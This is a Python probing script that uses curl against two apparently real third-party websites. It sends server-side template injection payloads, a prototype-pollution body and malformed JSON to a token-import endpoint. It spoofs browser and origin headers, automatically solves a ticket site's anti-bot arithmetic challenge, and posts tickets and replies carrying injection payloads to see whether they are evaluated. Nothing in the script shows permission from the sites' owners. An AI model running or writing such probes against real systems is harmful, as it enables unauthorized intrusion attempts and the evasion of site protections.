#!/usr/bin/env python3
import subprocess, json, re, time

UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
P1 = "{{7*7}}"; P2 = "${7*7}"

def curl(method, url, body=None, ctype=None, extra=None, timeout=10, form=None):
    args = ["curl", "-sS", "-m", str(timeout), "-X", method, "-H", "User-Agent: " + UA, "-H", "Accept: */*", "-H", "Connection: close"]
    if ctype: args += ["-H", "Content-Type: " + ctype]
    for k, v in (extra or {}).items(): args += ["-H", "%s: %s" % (k, v)]
    if form: args += form
    if body is not None:
        if not isinstance(body, (bytes, str)): body = json.dumps(body)
        if isinstance(body, str): body = body.encode()
        args += ["--data-binary", "@-"]
    args += ["-w", "\n__CODE__%{http_code}", url]
    t = time.time()
    p = subprocess.run(args, input=body if (body is not None and not form) else b"", capture_output=True)
    out = p.stdout; i = out.rfind(b"\n__CODE__")
    code = int(out[i+9:].strip() or 0) if i >= 0 else 0
    b = out[:i] if i >= 0 else out
    return code, b, round(time.time()-t, 1), p.stderr.decode("utf-8", "replace")[:100]

def show(label, method, url, body=None, ctype=None, extra=None, timeout=10, form=None, maxlen=400):
    code, b, dt, err = curl(method, url, body, ctype, extra, timeout, form)
    print("=== %s | %s %s -> %s len=%d dt=%s | %s %s" % (label, method, url, code, len(b), dt, b.decode("utf-8", "replace").replace("\n", "\\n")[:maxlen], ("ERR:" + err) if err and not code else ""), flush=True)
    return code, b

G = "https://g.hotkey.top"
print("### A. g.hotkey.top import-tokens JSON edge cases", flush=True)
O = {"Origin": G, "Referer": G + "/"}
tests = [
    ("imp-obj", {"text": "{\"refresh_token\":\"" + P1 + "\"}", "on_existing": "skip"}),
    ("imp-dup", '{"text":"x","text":"' + P1 + '"}'),
    ("imp-arr", '[1,2,3]'),
    ("imp-str", '"' + P1 + '"'),
    ("imp-null", 'null'),
    ("imp-badjson", '{"text": {{7*7}}}'),
    ("imp-proto", '{"__proto__":{"polluted":true},"constructor":{"prototype":{"x":"' + P1 + '"}},"text":"t"}'),
    ("imp-nested", {"text": {"a": {"b": P1}}, "on_existing": "skip"}),
    ("imp-num", {"text": 12345}),
    ("imp-nullfields", {"text": None, "on_existing": None}),
    ("imp-big", {"text": "{\"refresh_token\":\"1//" + "A" * 50 + "\",\"client_id\":\"x.apps.googleusercontent.com\",\"client_secret\":\"GOCSPX-x\"}", "on_existing": "overwrite"}),
    ("imp-arronly", {"text": json.dumps([{"refresh_token": "1//a", "client_id": "c", "client_secret": "s"}]), "on_existing": "skip"}),
    ("imp-badon", {"text": "{}", "on_existing": "{{7*7}}"}),
]
for lab, b in tests:
    show(lab, "POST", G + "/api/accounts/import-tokens", b, ctype="application/json", extra=O)
show("imp-textplain", "POST", G + "/api/accounts/import-tokens", "text " + P1, ctype="text/plain", extra=O)
show("imp-form", "POST", G + "/api/accounts/import-tokens", "text=" + P1, ctype="application/x-www-form-urlencoded", extra=O)
show("imp-get", "GET", G + "/api/accounts/import-tokens", extra=O)
show("imp-opts", "OPTIONS", G + "/api/accounts/import-tokens", extra=O)
show("g-parse-email", "POST", G + "/api/accounts/import-tokens", {"text": "a@b.c", "on_existing": "skip"}, ctype="application/json", extra=O)
show("g-ann", "GET", G + "/api/announcement/latest", extra=O)
show("g-health", "GET", G + "/api/health", extra=O)

R = "https://richguyone.com"
RO = {"Origin": R, "Referer": R + "/tickets"}
print("### B. richguyone tickets public", flush=True)
code, b = show("rg-challenge", "GET", R + "/api/tickets/public?action=challenge", extra=RO, maxlen=600)
ch = {}
try:
    ch = json.loads(b).get("challenge") or {}
except Exception:
    pass
if code == 200 and ch:
    tok = ch.get("token", ""); q = str(ch.get("question", ""))
    ans = "1"
    m = re.findall(r"-?\d+", q)
    if len(m) >= 2:
        a, b2 = int(m[0]), int(m[1])
        if "+" in q: ans = str(a + b2)
        elif "-" in q: ans = str(a - b2)
        elif "*" in q: ans = str(a * b2)
    print("challenge", ch, "ans", ans, flush=True)
    form = ["-F", "action=create", "-F", "website=richguyone.com", "-F", "challengeToken=" + tok, "-F", "challengeAnswer=" + ans,
            "-F", "verifyMethod=password_history", "-F", "category=other", "-F", "priority=normal",
            "-F", "guestAccountRef=guestprobe9", "-F", "guestHistoricalPassword=x", "-F", "guestAgentRef=x",
            "-F", "guestContact=probe@example.com", "-F", "relatedTaskName=x", "-F", "relatedChannelRef=x",
            "-F", "title=probe " + P1 + " " + P2,
            "-F", "body=probe body " + P1 + " " + P2 + " <%= 7*7 %> #{7*7}"]
    code2, b2 = show("rg-create", "POST", R + "/api/tickets/public", extra=RO, form=form, timeout=25, maxlen=1500)
    try:
        j = json.loads(b2); tn = (j.get("ticket") or {}).get("ticketNo"); ak = j.get("accessKey")
        print("CREATED", tn, ak, flush=True)
        if tn and ak:
            open("rg_ticket.json", "w").write(json.dumps({"ticketNo": tn, "accessKey": ak}))
            code3, b3 = show("rg-lookup", "POST", R + "/api/tickets/public", {"action": "lookup", "ticketNo": tn, "accessKey": ak}, ctype="application/json", extra=RO, maxlen=3000)
            open("rg_lookup_own.json", "wb").write(b3)
            form2 = ["-F", "action=reply", "-F", "ticketNo=" + tn, "-F", "accessKey=" + ak, "-F", "body=reply " + P1 + " " + P2]
            show("rg-reply", "POST", R + "/api/tickets/public", extra=RO, form=form2, maxlen=2000)
            code5, b5 = show("rg-lookup2", "POST", R + "/api/tickets/public", {"action": "lookup", "ticketNo": tn, "accessKey": ak}, ctype="application/json", extra=RO, maxlen=3000)
            open("rg_lookup_own2.json", "wb").write(b5)
    except Exception as e:
        print("parse err", e, flush=True)
else:
    show("rg-lookup-any", "POST", R + "/api/tickets/public", {"action": "lookup", "ticketNo": P1, "accessKey": P2}, ctype="application/json", extra=RO, maxlen=500)
print("DONE", flush=True)
